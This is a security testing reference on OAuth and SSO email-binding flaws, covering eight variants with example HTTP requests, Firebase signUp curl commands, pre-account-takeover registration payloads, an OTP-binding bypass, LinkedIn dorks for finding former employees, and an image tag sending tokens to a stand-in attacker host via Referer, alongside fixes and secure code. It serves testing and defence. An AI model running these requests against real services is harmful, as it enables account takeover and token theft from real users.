# OAuth and SSO Email Identity Binding Flaws

## Overview

OAuth/SSO binding flaws: trusting client-supplied email w/o token validation, unverified email claims, mapping on mutable attributes, missing `email_verified` check, no `iss`/`aud` validation, tokens in traversable URL paths.

Root cause: server trusts identity claim it hasn't verified. Fix: validate server-side, check `email_verified`, bind to immutable `sub`, confirm `iss`, no tokens in URL query params.

---

## Indicators of Vulnerability

- Login POSTs both `token` (or `accessToken`, `id_token`, `code`) **and** email/username in same body — email client-controlled
- Server response reflects email from request rather than provider's `/userinfo` response
- OAuth account linking shows "We found existing account with this email" and auto-links without re-verification
- Firebase `firebaseConfig`/`apiKey` in JS source; requests to `identitytoolkit.googleapis.com`; `firebaseapp.com` in cookies
- Multiple auth domains (`sso.*`, `auth.*`, `login.*`) sharing downstream apps — dual-IDP architecture
- JWT `iss` differs across auth paths; app doesn't reject tokens from unexpected issuers
- Login redirect param (`.done`, `redirect_uri`, `next`) whose validated prefix escapable with `../`
- Auth token appended as URL query parameter after provider redirect

---

## Variants

### Variant 1 — Email Parameter Trusted Without Token Validation

```http
POST /api/auth/google-login HTTP/1.1
Host: target.example.com
Content-Type: application/x-www-form-urlencoded

accessToken=<attacker_own_valid_token>&login=victim@gmail.com
```

```
POST /loginProccess.do HTTP/1.1
Host: target.example.com

sometokenparameter=&andiforgotittoo=&id=[VICTIM_EMAIL]
```

**Root cause:** correct flow calls `https://www.googleapis.com/oauth2/v1/tokeninfo?access_token=<token>`, verifies returned `email` matches claimed login. Skipping verification makes access token useless as proof.

---

### Variant 2 — Unverified Email from Permissive OAuth Provider

Some providers allow accounts with unconfirmed email. Attacker registers OAuth account at permissive provider using victim's email (no inbox access needed), uses that OAuth flow at target app → app sees victim's email, auto-links.

**Affected scenarios:** social login flows linking by email; "Connect your account" flows trusting OAuth email without re-verification; apps auto-linking on "existing account with this email."

---

### Variant 3 — Mutable Username/Email Used for Account Mapping

App maps OAuth identities to internal accounts using mutable attribute (username, display name, email) instead of immutable `sub`.

**Immutable vs mutable:**
- `sub` — stable unique per-user identifier; correct binding target
- `email` — mutable; user can change it; Google Workspace allows email transfer
- `username`/`name` — mutable; changeable on Twitter/X, GitHub, GitLab, Discord

**Exploit (username recycling):**
1. Create account linked to provider under `@alice`
2. Change provider username to `@alice_new` (freeing `@alice`)
3. Register new provider account as `@alice`
4. Log in to target — app maps by username → lands in Account A

---

### Variant 4 — Firebase Unverified ID Token

Firebase issues JWT immediately on signup — before email verification. If backend validates signature but not `email_verified`, attacker registers `admin@company.com`, gets signed JWT with `email_verified: false`, gains domain-based access.

**Indicators:**

| Indicator | Where to Find |
|-----------|---------------|
| `firebaseConfig` or `apiKey` | Page source, JS bundles |
| Requests to `identitytoolkit.googleapis.com` | Network traffic |
| `firebaseapp.com` in cookies/storage | Browser dev tools |
| `google-services.json` | Android APK decompilation |
| `GoogleService-Info.plist` | iOS IPA decompilation |
| `firebase.auth()` calls | JavaScript source |

```bash
# Step 1: Register arbitrary email via Identity Platform API
curl -s 'https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=<FIREBASE_API_KEY>' \
  -H 'Content-Type: application/json' \
  --data-binary '{"email": "admin@target-domain.com", "password": "AttackerPassword123", "returnSecureToken": true}'

# Step 2: Verify token is unverified
FIREBASE_JWT=$(jq -r .idToken firebase_auth.json)
echo $FIREBASE_JWT | cut -d. -f2 | base64 -d 2>/dev/null | jq .
# Expected: "email_verified": false

# Step 3: Call protected endpoints
curl -s 'https://target.example.com/api/protected-endpoint' \
  -H 'Authorization: Bearer <FIREBASE_JWT>'
```

```javascript
// VULNERABLE: Only checks JWT signature
const decoded = await admin.auth().verifyIdToken(token);
return decoded;  // email_verified never checked

// SECURE: Checks both
const decoded = await admin.auth().verifyIdToken(token);
if (!decoded.email_verified) {
  throw new Error('Email not verified');
}
```

---

### Variant 5 — Pre-Account Takeover via External IDP Registration

Org exposes internal SSO for employees and external self-registration IDP. External IDP doesn't enforce email verification and doesn't blocklist corporate domains. Attacker pre-registers with victim's corporate email before victim enrolls → when victim's SSO triggers account linking, attacker's pre-registered account merges.

**Attack flow:**
```
1. Identify external-facing IDP registration endpoints
2. Attempt registration using target corporate email (@company.com)
3. Check if registration succeeds without verification
4. Wait for victim to initiate SSO login
5. Check if attacker's account now has access to SSO-linked resources
```

```http
POST /register HTTP/1.1
Host: auth.target.example.com
Content-Type: application/json

{
  "email": "employee@target.example.com",
  "password": "AttackerPassword123!",
  "firstName": "Former",
  "lastName": "Employee"
}
```

**Variations:** Pre-ATO via social login; email normalization pre-ATO (register `victim+anything@company.com`); Unicode normalization (`victım@company.com`).

---

### Variant 6 — AccountKit / Phone-OTP Session Binding Not Enforced

Two chained flaws: OTP confirmation doesn't verify code was sent to presented phone number; relying party doesn't validate `client_id` (audience) of tokens.

**Bug 1 — OTP verification bypass:**
```http
POST /update/async/phone/confirm/?dpr=2 HTTP/1.1
Host: www.accountkit.com

new_phone_number=[VICTIM_PHONE]&update_request_code=[ATTACKER_CODE]&confirmation_code=[ATTACKER_OTP]&user=0&__a=1&...
```

Response sets `aks` cookie with victim's AccountKit token — despite attacker's OTP code being used for different phone.

**Bug 2 — Missing client_id validation:**
```http
POST /v2/auth/login/accountkit?locale=en HTTP/1.1
Host: api.oauth-rp.example.com

{"token":"[VICTIM_AKS_TOKEN]","id":""}
```

---

### Variant 7 — Dual IDP Architecture: `iss` Claim Not Checked

Org runs internal SSO + external self-registration IDP. Internal apps grant access based on email claim without validating `iss`. Former employee's internal account purged but app permissions persist. Attacker registers on external IDP with former employee's email.

**LinkedIn dorks for former employees:**
```
site:linkedin.com inurl:/in "field systems" "target company" -intitle:target -inurl:posts
site:linkedin.com inurl:/in "former" "target company" "engineer"
```

```http
POST /register HTTP/1.1
Host: auth.target.example.com
Content-Type: application/json

{
  "email": "former.employee@target.example.com",
  "password": "AttackerPassword123!"
}
# No email verification → account immediately usable
```

---

### Variant 8 — OAuth Code/Token Theft via Redirect Path Traversal + CSP Gap

Redirect parameter validated by prefix only → `../` traversal redirects tokens to page with no/weaker CSP → attacker-posted `<img>` on that page → browser loads image → Referer header contains full URL with tokens.

**Step 1 — Path traversal:**
```
.done=https://www.target.example.com/signin/oauth/../../help/forum/en-us/72157668446997150/page14/
```

**Step 2 — Embed external image bypassing proxy:**
```html
<img src="\/\/www.attacker-server.example.com/pixel.jpg" />
```

**Replay tokens:**
```
https://www.target.example.com/signin/oauth/?token={stolen-token}&session={stolen-session}
```

---

## Validation

```http
# Verify identity of authenticated session
GET /api/me HTTP/1.1
Host: target.example.com
Authorization: Bearer <obtained-token>
```

**Email verification token not bound to email (pre-ATO):** Verification links of form `https://target.example.com/register/verify/{email}/{token}` — if token validated independently of email: use own token with victim's email in URL.

---

## Key Takeaways

**`sub` vs `email`:** Always bind OAuth identities to immutable `sub`. Email/username mutable → username recycling, email reassignment.
**`email_verified` in Firebase:** JWT signature doesn't imply verified email. Explicitly check `decoded.email_verified === true`.
**`iss` in dual-IDP architectures:** Validate `iss` claim — restrict which issuers trusted for privileged access.
**`client_id`/audience:** Tokens scoped to specific client. Relying parties must validate `aud` matches own registered ID.
**OTP-to-phone binding:** OTP confirmation must validate `(phone, code)` pair as atomic unit.
**Redirect parameter validation:** Prefix-based validation insufficient — use exact-match allowlist. Tokens in URL query params exposed to Referer headers, logs, redirect chains.
**CSP uniformity:** Gap on any page of origin exploitable if auth tokens appear in URLs referencing that origin.
**Former employee access:** Purging IdP account insufficient if app permissions are email-based. Tie access controls to verified `sub` + `iss`, revoke at offboarding.
